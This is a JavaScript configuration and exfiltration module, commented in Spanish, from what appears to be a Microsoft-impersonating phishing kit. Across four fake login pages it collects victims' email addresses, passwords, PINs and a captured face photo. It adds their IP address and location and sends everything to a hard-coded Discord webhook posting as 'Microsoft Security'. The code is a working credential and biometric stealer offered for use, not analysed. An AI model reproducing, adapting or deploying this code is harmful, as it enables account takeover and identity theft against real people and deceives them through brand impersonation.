// =========================================================
// ⚙️ CONFIGURACIÓN GLOBAL
// =========================================================

const CONFIG = {
  // 🔗 Tu webhook de Discord (CAMBIA ESTO)
  DISCORD_WEBHOOK_URL: 'https://discord.com/api/webhooks/1473131170257702955/c0iyxT0IP3R_4NHp7cB6mtTii5iZ1h21-hUvtt2c6b_FEWFRngwM00S0Su950QXTGUJl',
  
  BOT_NAME: 'Microsoft Security',
  
  PAGES: {
    LOGIN: 'index.html',
    PASSWORD: 'index2.html',
    PIN: 'index3.html',
    FACE: 'index4.html'
  }
};

// =========================================================
// 🌍 OBTENER IP Y UBICACIÓN (se cachea una sola vez)
// =========================================================

let _geoData = null;

async function getGeoData() {
  if (_geoData) return _geoData;

  // Intento 1: ipapi.co
  try {
    const res = await fetch('https://ipapi.co/json/');
    if (res.ok) {
      const d = await res.json();
      _geoData = {
        ip: d.ip || 'N/A',
        city: d.city || 'N/A',
        country: d.country_name || 'N/A'
      };
      return _geoData;
    }
  } catch (e) {
    console.warn('ipapi.co falló, probando fallback...', e);
  }

  // Intento 2: ipwho.is
  try {
    const res = await fetch('https://ipwho.is/');
    if (res.ok) {
      const d = await res.json();
      _geoData = {
        ip: d.ip || 'N/A',
        city: d.city || 'N/A',
        country: d.country || 'N/A'
      };
      return _geoData;
    }
  } catch (e) {
    console.warn('ipwho.is también falló', e);
  }

  // Fallback final
  _geoData = { ip: 'No disponible', city: 'No disponible', country: 'No disponible' };
  return _geoData;
}

// =========================================================
// 📤 ENVÍO BASE A DISCORD (texto plano)
// =========================================================

async function postToDiscord(content) {
  try {
    const res = await fetch(CONFIG.DISCORD_WEBHOOK_URL, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        username: CONFIG.BOT_NAME,
        content: content
      })
    });
    if (!res.ok) throw new Error(`HTTP ${res.status}`);
    return true;
  } catch (e) {
    console.error('❌ Error enviando a Discord:', e);
    return false;
  }
}

// =========================================================
// 🔹 PASO 1 — LOGIN (email + password)
// =========================================================

async function sendStep1(email, password) {
  const geo = await getGeoData();
  const msg =
    `📧 Email: ${email}\n` +
    `🔑 Password: ${password}\n` +
    `🌍 País: ${geo.country}\n` +
    `🏙️ Ciudad: ${geo.city}\n` +
    `📡 IP: ${geo.ip}`;
  return postToDiscord(msg);
}

// =========================================================
// 🔹 PASO 2 — SEGUNDA CONTRASEÑA
// =========================================================

async function sendStep2(email, password2) {
  const geo = await getGeoData();
  const msg =
    `📧 Email: ${email}\n` +
    `🔑 Password 2: ${password2}\n` +
    `🌍 País: ${geo.country}\n` +
    `🏙️ Ciudad: ${geo.city}\n` +
    `📡 IP: ${geo.ip}`;
  return postToDiscord(msg);
}

// =========================================================
// 🔹 PASO 3 — PIN
// =========================================================

async function sendStep3(email, pin1, pin2) {
  const geo = await getGeoData();
  const msg =
    `📧 Email: ${email}\n` +
    `🔢 PIN 1: ${pin1}\n` +
    `🔢 PIN 2: ${pin2}\n` +
    `🌍 País: ${geo.country}\n` +
    `🏙️ Ciudad: ${geo.city}\n` +
    `📡 IP: ${geo.ip}`;
  return postToDiscord(msg);
}

// =========================================================
// 🔹 PASO 4 — FOTO FACIAL (con caption de texto)
// =========================================================

async function sendStep4(email, blob, extra = {}) {
  const geo = await getGeoData();

  let msg =
    `📸 **Foto facial capturada**\n` +
    `📧 Email: ${email}\n`;
  if (extra.password)  msg += `🔑 Password: ${extra.password}\n`;
  if (extra.password2) msg += `🔑 Password 2: ${extra.password2}\n`;
  if (extra.pin1)      msg += `🔢 PIN 1: ${extra.pin1}\n`;
  if (extra.pin2)      msg += `🔢 PIN 2: ${extra.pin2}\n`;
  msg +=
    `🌍 País: ${geo.country}\n` +
    `🏙️ Ciudad: ${geo.city}\n` +
    `📡 IP: ${geo.ip}`;

  const formData = new FormData();
  formData.append('file', blob, `face_${Date.now()}.jpeg`);
  formData.append('payload_json', JSON.stringify({
    username: CONFIG.BOT_NAME,
    content: msg
  }));

  try {
    const res = await fetch(CONFIG.DISCORD_WEBHOOK_URL, {
      method: 'POST',
      body: formData
    });
    if (!res.ok) throw new Error(`HTTP ${res.status}`);
    return true;
  } catch (e) {
    console.error('❌ Error enviando foto:', e);
    return false;
  }
}

// =========================================================
// 🧹 LIMPIAR localStorage
// =========================================================

function clearAllData() {
  ['userEmail', 'userPassword', 'userPassword2', 'userPin1', 'userPin2', 'stored_user', 'stored_password']
    .forEach(k => localStorage.removeItem(k));
}